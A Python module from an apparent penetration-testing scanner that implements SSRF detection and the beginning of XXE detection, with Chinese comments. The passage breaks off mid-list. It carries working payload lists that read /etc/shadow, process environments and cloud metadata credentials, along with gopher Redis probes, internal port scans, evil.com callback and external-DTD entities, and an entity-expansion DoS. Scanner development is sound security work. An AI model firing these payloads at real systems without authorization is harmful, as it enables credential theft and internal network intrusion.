# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/net_ssrf_engines.py
"""net_ssrf_engines —— 由 net_engines.py（net_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import random
from urllib.parse import quote, unquote
from vulnclaw.core.utils import (
    async_get, async_post, build_attack_url, CLOUD_METADATA_ENDPOINTS,
)
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.oob_channel import local_oob_ldap_base, wait_local_oob
from vulnclaw.engines.base import BaseEngine, is_server_output
from typing import Dict, List, Optional, Tuple


class SSRFEngine(BaseEngine):
    """SSRF 服务端请求伪造检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: HTTP/HTTPS 内网 IP/段回连（127.0.0.1、10/172/192 段、IPv6）、file:// 本地文件读取、云元数据端点、dict/gopher/ftp 等非 HTTP 协议、URL 绕过与地址变形（整数/十六进制 IP、DNS rebind）；命中可由交互式回显或 OOB 盲打（Interactsh / 本地回环）确认。
    - cannot_detect: 服务端不出网且无任何回显时无法确认（OOB 无效）；加密/不可解包的 HTTPS 链路中回连特征不可见；WAF 拦截使注入参数不生效；非参数级上下文（纯 GET 无注入点）不在覆盖范围。
    - 前置条件: 存在可由服务端作为请求目标发出去的 URL 类参数（url/path/redirect/callback 等）；服务端需会出站请求（DNS/HTTP OOB 通道可用或响应会回显）；目标可达。
    """

    name = "ssrf"
    description = "SSRF 服务端请求伪造检测引擎"

    # 覆盖全部 payload（内网IP/段、云元数据、file/dict/gopher/ftp 协议、
    # URL 绕过、地址变形、内网端口扫描）。
    # 历史：原max_payloads=20 会把协议/变形/端口段整体截断，导致真实扫描
    # 与 fixture 均漏检 file://、dict://、整数 IP 绕过、SSH banner 等核心场景。
    #
    # 2026-10-06 修正：20 → 80 **仍然不够**。实际 payload 总数已增长到 **89 条**
    # （注释里"≈70 个"早已过期，恰恰是它掩盖了截断问题），而端口扫描段
    # （SSH/MySQL/PostgreSQL/Redis/MongoDB/ES/Kafka/Zookeeper/Memcached）
    # 的起始索引**正好是 80** ⇒ `payloads[:80]` 只取索引 0..79，
    # **整段 9 条端口 payload 被整段切掉**（实测 `get_payloads('url')`
    # 返回 80 条且不含任何 `:22`）。
    # 症状：`tests/fixtures/engines/ssrf.yaml::ssh_banner_reflected`
    # 在 fixture_health_check 里长期报 BAD（假正例）——
    # **不是 fixture 写错，是引擎够不着那个 payload**。
    #
    # ⇒ 改为不设上限（None = 全量）。理由：SSRF 的判定是"任一payload 命中"
    #   ⇒ 截断只损失覆盖、不产生误报；端口扫描段承载的是内网服务识别能力，
    #   砍掉等于能力回退。慢速场景仍由 is_static（payloads[:8]）与
    #   compliant 模式（每 payload sleep 0.3）另行控制，不受此处影响。
    # 回归锁：tests/test_ssrf_payload_coverage.py 断言端口段全量可达。
    max_payloads = None  # 全量（89 条）——勿再改小，会切掉端口扫描段

    # 优先测试的参数名
    priority_params = [
        "url", "path", "redirect", "redirect_uri", "callback", "return",
        "next", "goto", "src", "source", "file", "load", "fetch",
        "proxy", "dest", "target", "link", "href", "image", "img",
        "avatar", "profile_picture", "photo", "cover", "thumbnail",
        "download", "export", "import", "backup", "restore",
        "webhook", "callback_url", "return_url", "success_url",
        "failure_url", "error_url", "cancel_url"
    ]

    # ===== SSRF Payload =====
    payloads = [
        # ===== 内网 IP 探测 =====
        ("http://127.0.0.1", "localhost"),
        ("http://127.0.0.1:80", "localhost:80"),
        ("http://127.0.0.1:8080", "localhost:8080"),
        ("http://127.0.0.1:443", "localhost:443"),
        ("http://0.0.0.0", "0.0.0.0"),
        ("http://localhost", "localhost域名"),
        ("http://localhost:8080", "localhost域名:8080"),
        ("http://[::1]", "IPv6 localhost"),
        ("http://[::1]:8080", "IPv6 localhost:8080"),

        # ===== 内网 IP 段 =====
        ("http://10.0.0.1", "10.0.0.1"),
        ("http://10.0.0.1:80", "10.0.0.1:80"),
        ("http://10.0.0.2", "10.0.0.2"),
        ("http://172.16.0.1", "172.16.0.1"),
        ("http://172.17.0.1", "172.17.0.1"),
        ("http://172.18.0.1", "172.18.0.1"),
        ("http://192.168.1.1", "192.168.1.1"),
        ("http://192.168.1.1:80", "192.168.1.1:80"),
        ("http://192.168.0.1", "192.168.0.1"),
        ("http://192.168.100.1", "192.168.100.1"),

        # ===== 云元数据（统一权威清单，避免与云容器/业务逻辑引擎硬编码不一致） =====
        *CLOUD_METADATA_ENDPOINTS,

        # ===== 文件协议 =====
        ("file:///etc/passwd", "file协议-passwd"),
        ("file:///etc/hosts", "file协议-hosts"),
        ("file:///proc/self/environ", "file协议-environ"),
        ("file:///c:/windows/win.ini", "file协议-win.ini"),
        ("file:///etc/shadow", "file协议-shadow"),
        ("file:///var/log/apache/access.log", "file协议-apache日志"),
        ("file:///var/log/nginx/access.log", "file协议-nginx日志"),

        # ===== 其他协议 =====
        ("dict://127.0.0.1:6379/info", "dict协议-Redis"),
        ("dict://127.0.0.1:3306", "dict协议-MySQL"),
        ("dict://127.0.0.1:5432", "dict协议-PostgreSQL"),
        ("gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a", "gopher协议-Redis"),
        ("ftp://127.0.0.1", "ftp协议"),
        ("ftp://127.0.0.1:21", "ftp协议:21"),
        ("ftp://anonymous:anonymous@127.0.0.1", "ftp匿名登录"),
        ("http://localhost:9200", "Elasticsearch"),
        ("http://localhost:5601", "Kibana"),
        ("http://localhost:9090", "Prometheus"),
        ("http://localhost:3000", "Grafana"),
        ("http://localhost:8080/actuator/env", "Spring Actuator"),
        ("http://localhost:8080/druid/index.html", "Druid监控"),

        # ===== URL 绕过 =====
        ("http://127.0.0.1@evil.com", "@绕过"),
        ("http://evil.com@127.0.0.1", "@绕过反向"),
        ("http://127.0.0.1#evil.com", "#绕过"),
        ("http://127.0.0.1.evil.com", "域名伪装"),
        ("http://127.0.0.1%23evil.com", "%23绕过"),
        ("http://127.0.0.1%2f..", "路径绕过"),
        ("http://127.0.0.1/../evil.com", "目录绕过"),
        ("http://127.0.0.1:80@evil.com", "端口绕过"),

        # ===== DNS rebind / 通配解析域名（解析到 127.0.0.1，绕过域名黑名单）=====
        ("http://127.0.0.1.nip.io", "DNS rebind(nip.io)"),
        ("http://localtest.me", "DNS rebind(localtest.me)"),
        ("http://rebind-vlcc.internal", "DNS rebind(内网域名)"),

        # ===== 地址变形（整数/十六进制/短IP/八进制） =====
        ("http://2130706433", "整数IP-127.0.0.1"),
        ("http://2130706433:8080", "整数IP-127.0.0.1:8080"),
        ("http://0x7f000001", "十六进制IP"),
        ("http://0x7f000001:8080", "十六进制IP:8080"),
        ("http://0x7f.0.0.1", "十六进制分段IP"),
        ("http://0x7f.0.0.1:8080", "十六进制分段IP:8080"),
        ("http://127.1", "短IP"),
        ("http://127.1:8080", "短IP:8080"),
        ("http://0177.0.0.1", "八进制IP"),
        ("http://0177.0.0.1:8080", "八进制IP:8080"),

        # ===== 内网端口扫描 =====
        ("http://127.0.0.1:22", "SSH端口"),
        ("http://127.0.0.1:3306", "MySQL端口"),
        ("http://127.0.0.1:5432", "PostgreSQL端口"),
        ("http://127.0.0.1:6379", "Redis端口"),
        ("http://127.0.0.1:27017", "MongoDB端口"),
        ("http://127.0.0.1:9200", "Elasticsearch端口"),
        ("http://127.0.0.1:9092", "Kafka端口"),
        ("http://127.0.0.1:2181", "Zookeeper端口"),
        ("http://127.0.0.1:11211", "Memcached端口"),
    ]

    # ===== SSRF 响应特征 =====
    SSRF_INDICATORS = [
        # 云元数据特征
        'ami-id', 'instance-id', 'public-keys', 'security-credentials',
        'meta-data', 'user-data', 'instance-identity',
        'computeMetadata', 'project-id', 'service-accounts',
        'ram/security-credentials', 'instance', 'api-version',

        # 内网服务特征
        'Redis', 'redis_version', 'MySQL', 'PostgreSQL', 'MongoDB',
        'Elasticsearch', 'Kibana', 'Prometheus', 'Grafana',
        'Druid', 'Stat Monitor', 'Zookeeper', 'Kafka',

        # 文件内容特征
        'root:', 'nobody:', 'daemon:', 'bin:',
        'internal_secret',  # 靶场/自建服务 SSRF 回显特征
        'Windows Registry', 'HKEY_LOCAL_MACHINE',
        '127.0.0.1', 'localhost',

        # 协议特征
        'ssh-rsa', 'SSH', 'ssh',
        '220', 'HELO', 'EHLO',
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        """
        检测 SSRF 漏洞

        检测流程：
        1. 快速探测：识别可能的 SSRF 参数
        2. 逐个测试 Payload
        3. 检测响应特征
        4. WAF 检测与绕过
        """
        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        # ===== 1. 快速探测：识别 SSRF 参数 =====
        if not await self._is_ssrf_param(url, param, parsed_query, session):
            self.log_debug(f"参数 {param} 不像是 SSRF 参数，跳过检测")
            return None

        # ===== 2. 获取 Payload =====
        payloads = self.reorder_payloads_by_param(param)

        # 如果是静态资源，减少 Payload
        if is_static:
            payloads = payloads[:8]

        # ===== 2.5 OOB 盲打通道（Interactsh 或本地回环，⑦）=====
        # 注入 http://<scanid>.<interactsh-domain>/ 到 url/redirect/file 参数，
        # DNS/HTTP 轮询命中即确认真 SSRF（不依赖响应回显，天然抗 WAF/CDN 过滤）；
        # 私网目标启用本地回环（settings.oob_base_url）时走 127.0.0.1 监听器闭环。
        interactsh_domain = kwargs.get('interactsh_domain', None)
        from vulnclaw.config import settings as _st
        _local_loop_active = bool(str(_st.oob_base_url or "").strip())
        if interactsh_domain or _local_loop_active:
            oob_finding = await self._test_ssrf_oob(
                url, param, parsed_query, session, interactsh_domain
            )
            if oob_finding:
                return oob_finding

        # ===== 3. 主检测循环 =====
        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                # 2026-10-18：控制面哨兵（[REQUEST-FAILED] / [REQUEST-DEDUPLICATED] /
                # [REQUEST-BREAKER] / [REQUEST-BUDGET] / Blocked by egress/…）不是服务端输出，
                # 其正文里的 127.0.0.1 / localhost 只是框架在自述"我没真的发出去"。
                # 跳过本 payload —— **只收紧"本次无可用证据"，不放宽任何判定口径**：
                # 两侧都是真实响应时，下方 _has_ssrf_indicator / 云元数据 / diff 分支行为不变。
                if not is_server_output(status, text):
                    self.log_debug(f"非服务端响应 (status={status})，跳过 payload: {payload[:30]}")
                    continue

                # ===== 检测 WAF =====
                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                # ===== 检测 SSRF 响应特征（剥离 payload 反射后再匹配，防回显型误报）=====
                stripped_text = self._strip_payload_refl(text, payload)
                if self._has_ssrf_indicator(stripped_text):
                    evidence = self._extract_ssrf_evidence(text, payload)
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF({desc})',
                        'engine_confidence': '高',
                        'severity': 'High',
                        'confidence': 'high',
                        'evidence': evidence,
                        'diff_ratio': 0.5
                    }

                # ===== 检测云元数据 =====
                if self._is_cloud_metadata(stripped_text):
                    # 2026-10-19（去重）：云元数据命中即返回。原实现会继续落到
                    # 下方"响应长度异常"分支 —— 同一条 URL 对同一 payload 产出
                    # 两个 finding（云元数据 + 疑似），第二个纯属噪声。
                    # _is_cloud_metadata 命中本身就是"响应内容异常"的真信号，
                    # 不需要再靠长度 diff 补一刀。
                    _cm_diff, _cm_ratio = self.has_response_diff(
                        normal_resp,
                        (status, text, {}),
                        threshold=0.3
                    )
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF-云元数据({desc})',
                        'engine_confidence': '高',
                        'evidence': f"检测到云元数据: {self._extract_cloud_metadata(text)}",
                        'diff_ratio': _cm_ratio,
                        'cloud_metadata': True
                    }

                # ===== 检测响应长度异常 =====
                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.3
                )
                if has_diff and len(text) > 100:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF-疑似({desc})',
                        'engine_confidence': '中',
                        'evidence': f"响应长度异常变化 {diff_ratio:.1%}",
                        'diff_ratio': diff_ratio
                    }

            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"SSRF 检测异常 {param}: {e}")

        return None

    async def _is_ssrf_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        """判断参数是否可能用于 SSRF"""
        # 检查参数名
        for p in self.priority_params:
            if p == param.lower():
                return True

        # 2026-10-19（误报放大器修复，fail-closed）：参数值本身是 URL 形态
        # （http(s):// 或协议相对 // 开头）⇒ 该参数承载的是"请求目标"，
        # 是 SSRF 的高置信召回信号，无需探测直接放行。
        original_value = ""
        try:
            from urllib.parse import parse_qs as _parse_qs, urlsplit as _urlsplit
            _query = _urlsplit(url).query or parsed_query or ""
            original_value = (_parse_qs(_query).get(param) or [""])[0]
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")
        value_lower = (original_value or "").strip().lower()
        if value_lower.startswith(("http://", "https://", "//")):
            return True

        # 尝试简单的 SSRF 探测
        try:
            test_payload = "http://127.0.0.1:8080"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await async_get(test_url, session=session, timeout=5)

            if isinstance(resp, tuple):
                text = resp[1]
            else:
                text = await resp.text()

            # 如果响应中包含 URL 相关关键词，可能是 SSRF
            url_keywords = ['http', 'url', 'redirect', 'location', 'fetch']
            if any(kw in text.lower() for kw in url_keywords):
                return True
            # 2026-10-19：探测响应直接命中 SSRF 指标（云 metadata / 内网特征）
            # ⇒ 服务端把我们注入的目标请求出去并返回了特征内容，这是内容级证据
            # （与 _has_ssrf_indicator 同源），属强召回信号，非报告层硬补。
            if self._has_ssrf_indicator(text):
                return True
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")

        # 2026-10-19：兜底由 return True 改为 return False（fail-closed）。
        # 原逻辑"证明不了是 SSRF 参数就当它是" ⇒ payload 打任意参数（误报放大器）；
        # 上面已有三路召回信号：① 参数名 priority_params ② 探测响应含 URL 关键词
        # ③ 参数值本身是 URL 形态。三路都不命中 ⇒ 按"非 SSRF 参数"跳过。
        return False

    @staticmethod
    def _strip_payload_refl(text: str, payload: str) -> str:
        """剥离响应中 payload 的反射形态，返回剩余文本（防回显型误报）。

        与 K 轮'响应出现次数 > payload 内嵌次数才算命中的防御一致：
        payload 里的 localhost/127.0.0.1 被页面原样回显时不构成 SSRF 特征。
        """
        if not text or not payload:
            return text or ""
        out = text
        for form in {
            payload,
            quote(payload, safe=""),
            unquote(payload),
            payload.replace("@", "%40"),
        }:
            if form:
                out = out.replace(form, "")
        return out

    def _has_ssrf_indicator(self, text: str) -> bool:
        """检测 SSRF 响应特征"""
        text_lower = text.lower()
        for indicator in self.SSRF_INDICATORS:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_ssrf_evidence(self, text: str, payload: str) -> str:
        """提取 SSRF 证据"""
        # 提取 Payload 中的域名/IP
        url_match = re.search(r'http://([^/\s"\']+)', payload)
        if url_match:
            target = url_match.group(1)
            if target in text:
                return f"响应中包含目标地址: {target}"

        # 提取云元数据特征
        for indicator in ['ami-id', 'instance-id', 'meta-data', 'user-data']:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]

        return text[:200]

    def _is_cloud_metadata(self, text: str) -> bool:
        """检测是否为云元数据响应"""
        cloud_indicators = [
            'ami-id', 'instance-id', 'security-credentials',
            'meta-data', 'user-data', 'instance-identity',
            'computeMetadata', 'project-id', 'service-accounts',
            'ram/security-credentials'
        ]
        text_lower = text.lower()
        for indicator in cloud_indicators:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_cloud_metadata(self, text: str) -> str:
        """提取云元数据内容"""
        lines = text.split('\n')
        result = []
        for line in lines:
            if any(kw in line.lower() for kw in ['ami-id', 'instance-id', 'meta-data', 'user-data']):
                result.append(line)
            if len(result) >= 5:
                break
        return '\n'.join(result[:5]) if result else text[:200]

    # ============================================================
    # OOB 盲打通道（Interactsh，⑦）
    # ============================================================
    OOB_PAYLOADS = [
        ("http://{scan_id}.{domain}/", "OOB-DNS/HTTP外带"),
        ("http://{scan_id}.{domain}/ssrf-probe", "OOB-HTTP路径探测"),
        ("http://{scan_id}.{domain}:80/?q=1", "OOB-HTTP带参探测"),
        ("https://{scan_id}.{domain}/", "OOB-HTTPS外带"),
    ]

    def _gen_scan_token(self) -> str:
        """生成短且唯一的 scan_id 用于 OOB 命中配对"""
        return f"sr{random.randint(100000, 999999)}"

    async def _test_ssrf_oob(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        interactsh_domain: str
    ) -> Optional[Dict]:
        """OOB 盲打：向 url/redirect/file 参数注入 http://<scanid>.<interactsh-domain>/

        判定逻辑：
        1. 注入唯一 scan_id 前缀域名，后端若发起请求会触发 DNS 解析与 HTTP 回调；
        2. 短轮询 Interactsh，命中（DNS/HTTP 回调包含 scan_id）即确认真 SSRF；
        3. 未命中返回 None，交由 verify 阶段 do_oob_poll 钩子做长轮询确认。

        本地回环模式：目标在本机/私网时（settings.oob_base_url 已由 scan_runner
        按目标判定启用），远端外带域不可达 → 注入 http://127.0.0.1:{port}/{scan_id}
        并轮询本机 hits 文件，命中即本地实锤。
        """
        from vulnclaw.config import settings as _st
        _local_base = str(_st.oob_base_url or "").strip().rstrip("/")
        _local_ldap = local_oob_ldap_base()

        if not interactsh_domain and not (_local_base and _local_ldap):
            return None

        from vulnclaw.modules.vuln_scanner.oob_interactsh import get_interactsh_poll

        scan_id = self._gen_scan_token()
        # P0 熔断：外发被封禁时整段跳过——不发注定无回连的注入请求，也不空等轮询
        from vulnclaw.core.oob_channel import is_oob_blocked, target_key_from_url
        _oob_target = target_key_from_url(url)
        if is_oob_blocked(_oob_target):
            logger.debug(f"SSRF OOB 熔断生效，跳过 {url} 的带外盲打")
            return None

        # ===== 本地回环：私网目标用 127.0.0.1 监听器闭环，不走 Interactsh =====
        if _local_base and _local_ldap:
            oob_records = []
            for oob_url, desc in (
                (f"{_local_base}/{scan_id}/", "SSRF-本地HTTP回连"),
                (f"{_local_base}/{scan_id}/ssrf-probe", "SSRF-本地路径探测"),
            ):
                attack_url = build_attack_url(url, param, oob_url, parsed_query)
                try:
                    resp = await async_get(attack_url, session=session, timeout=10, no_retry=True, allow_redirects=False)
                    if isinstance(resp, tuple):
                        oob_records.append((oob_url, resp[0]))
                except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                    logger.debug(f"SSRF OOB 请求失败 {oob_url}: {e}")
            if not oob_records:
                return None
            if await wait_local_oob(scan_id, timeout=8):
                return {
                    'url': url,
                    'parameter': param,
                    'payload': oob_records[0][0],
                    'type': 'SSRF-OOB本地回环确认',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"本地监听器命中 scan_id={scan_id}（HTTP/TCP 回连）: "
                        f"{oob_records[0][0]}"
                    ),
                    'diff_ratio': 0.9,
                    'oob_confirmed': True,
                    'method': 'oob_ssrf'
                }
            return None

        # 命中与扫描周期隔离：OOB 命中记录以 scan_id 前缀标识
        oob_records = []

        # 见 docs/records/incidents/2026-09-29-oob-webhook-url-false-negative.md —— webhook 通道的 domain 是 **URL 形态**（`webhook.site/<uuid>`），按 DNS 型模板拼会投递不到该 token 的收件箱 ⇒ 可达 SSRF 一律被误判成待人工复核。故 URL 型通道拼成「<host>/<uuid>/<scan_id>」（与 _poll_webhook「uuid 之后第一段 = token」同口径）；DNS 型沿用原模板。
        _dom = str(interactsh_domain or "").strip()
        if "/" in _dom:
            _host, _uid = _dom.split("/", 1)
            _probe_targets = [
                (f"http://{_host}/{_uid}/{scan_id}/", "OOB-HTTP外带"),
                (f"https://{_host}/{_uid}/{scan_id}/", "OOB-HTTPS外带"),
                (f"http://{_host}/{_uid}/{scan_id}/ssrf-probe", "OOB-HTTP路径探测"),
            ]
        else:
            _probe_targets = [
                (tpl.format(scan_id=scan_id, domain=_dom), d) for tpl, d in self.OOB_PAYLOADS
            ]

        for oob_payload, desc in _probe_targets:
            oob_url = oob_payload
            attack_url = build_attack_url(url, param, oob_url, parsed_query)
            try:
                # 禁跟随重定向：目标若把 url/redirect 参数反射进 Location，
                # 扫描器自身跟随 302 会主动请求 OOB 地址，产生"自回调"并误判实锤。
                resp = await async_get(attack_url, session=session, timeout=10, no_retry=True, allow_redirects=False)
                # OOB 不依赖响应回显：只要请求被服务端处理即可
                if isinstance(resp, tuple):
                    oob_records.append((oob_url, resp[0]))
            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                logger.debug(f"SSRF OOB 请求失败 {oob_url}: {e}")

        if not oob_records:
            return None

        # 短轮询（复用 verify 阶段的 Interactsh 通道）
        try:
            interactions = await asyncio.wait_for(
                get_interactsh_poll(interactsh_domain, timeout=8,
                                    target=_oob_target), timeout=10
            )
        except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug(f"SSRF OOB 轮询失败: {e}")
            interactions = []

        for inter in interactions:
            if not isinstance(inter, dict):
                continue
            raw = str(inter.get("raw-request", ""))
            details = str(inter.get("q-type", "")) + " " + str(inter.get("protocol", ""))
            if scan_id in raw or scan_id in details:
                return {
                    'url': url,
                    'parameter': param,
                    'payload': oob_url,
                    'type': f'SSRF-OOB盲打确认({desc})',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"Interactsh 命中 scan_id={scan_id}（{'DNS' if inter.get('q-type') else 'HTTP'}回调）: "
                        f"{raw[:200]}"
                    ),
                    'diff_ratio': 0.9,
                    'oob_confirmed': True,
                    'method': 'oob_ssrf'
                }

        # 短轮询未命中 → 返回 OOB-pending finding，交由 verify 阶段长轮询按 scan_id 配对确认
        # 只有"请求确实发出成功"的探测才产生 pending（防止不可达参数刷报告）
        if not oob_records:
            return None
        return {
            'url': url,
            'parameter': param,
            'payload': oob_records[0][0],
            'type': 'SSRF-OOB盲打待确认(DNS/HTTP外带)',
            'severity': 'Medium',
            'engine_confidence': '中（待OOB确认）',
            'confidence': 'low',
            'evidence': (
                f"已向参数 {param} 注入 Interactsh 探测域名，等待 DNS/HTTP 回调"
                f"（scan_id={scan_id}）"
            ),
            'diff_ratio': 0.3,
            'oob_pending': True,
            'oob_scan_id': scan_id,
            'oob_domain': interactsh_domain,
            'method': 'oob_ssrf'
        }

    # ============================================================
    # 内网端口扫描（增强版）
    # ============================================================

    async def scan_internal_ports(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        ports: List[int] = None
    ) -> List[Dict]:
        """
        通过 SSRF 扫描内网端口

        参数:
            url: 目标 URL
            param: SSRF 参数名
            parsed_query: 原始查询字符串
            session: aiohttp ClientSession
            ports: 要扫描的端口列表
        """
        if ports is None:
            ports = [22, 80, 443, 3306, 5432, 6379, 27017, 9200, 9092, 2181, 11211]

        findings = []

        for port in ports:
            payload = f"http://127.0.0.1:{port}"
            test_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(test_url, session=session, timeout=5)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                if status < 400 and len(text) > 10:
                    # 检测服务特征
                    service = self._detect_service_by_banner(text, port)
                    findings.append({
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'port': port,
                        'service': service,
                        'type': f'SSRF-内网服务发现({service})',
                        'engine_confidence': '中',
                        'evidence': f"端口 {port} 可访问，服务: {service}",
                        'diff_ratio': 0.5
                    })
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                logger.debug("suppressed exception (engine audit)")

        return findings

    def _detect_service_by_banner(self, text: str, port: int) -> str:
        """根据 Banner 和端口检测服务类型"""
        text_lower = text.lower()

        # 基于端口
        port_service_map = {
            22: 'SSH',
            3306: 'MySQL',
            5432: 'PostgreSQL',
            6379: 'Redis',
            27017: 'MongoDB',
            9200: 'Elasticsearch',
            9092: 'Kafka',
            2181: 'Zookeeper',
            11211: 'Memcached',
            80: 'HTTP',
            443: 'HTTPS',
            8080: 'HTTP-Alt',
        }

        # 基于 Banner
        banner_map = {
            'ssh': 'SSH',
            'mysql': 'MySQL',
            'postgresql': 'PostgreSQL',
            'redis': 'Redis',
            'mongodb': 'MongoDB',
            'elasticsearch': 'Elasticsearch',
            'kafka': 'Kafka',
            'zookeeper': 'Zookeeper',
            'memcached': 'Memcached',
        }

        for banner, service in banner_map.items():
            if banner in text_lower:
                return service

        return port_service_map.get(port, 'Unknown')


class XXEEngine(BaseEngine):
    name = "xxe"
    description = "XXE XML外部实体注入检测引擎"

    priority_params = [
        "xml", "data", "payload", "body", "content",
        "soap", "wsdl", "xsd", "dtd", "entity",
        "document", "request", "message", "envelope"
    ]

    payloads = [
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "Linux passwd"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><root>&xxe;</root>', "Linux hosts"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><root>&xxe;</root>', "Linux shadow"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>', "Windows win.ini"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/system32/drivers/etc/hosts">]><root>&xxe;</root>', "Windows hosts"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]><root>&xxe;</root>', "Linux environ"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:80/">]><root>&xxe;</root>', "内网HTTP探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>', "AWS元数据探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://metadata.google.internal/">]><root>&xxe;</root>', "GCP元数据探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><root/>', "参数实体-passwd"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://127.0.0.1:80/">%xxe;]><root/>', "参数实体-HTTP"),
        ('<?xml version="1.0"?><!DOCTYPE root SYSTEM "http://evil.com/xxe.dtd"><root>&xxe;</root>', "外部DTD"),
        ('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "UTF-8编码"),
        ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "UTF-16编码"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>', "PHP Base64编码"),
        ('<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></root>', "XInclude passwd"),
        ('<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://127.0.0.1:80/"/></root>', "XInclude HTTP"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://{{interactsh-domain}}">]><root>&xxe;</root>', "SSRF外带"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a">]><root>&xxe;</root>', "gopher协议-Redis"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa">]><root>&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;</root>', "实体爆炸-DoS"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///nonexistent">]><root>&xxe;</root>', "错误信息探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:9999/">]><root>&xxe;</root>', "端口探测"),
    ]

    XXE_INDICATORS = [
        'root:', 'nobody:', 'daemon:', 'bin:', 'sys:',
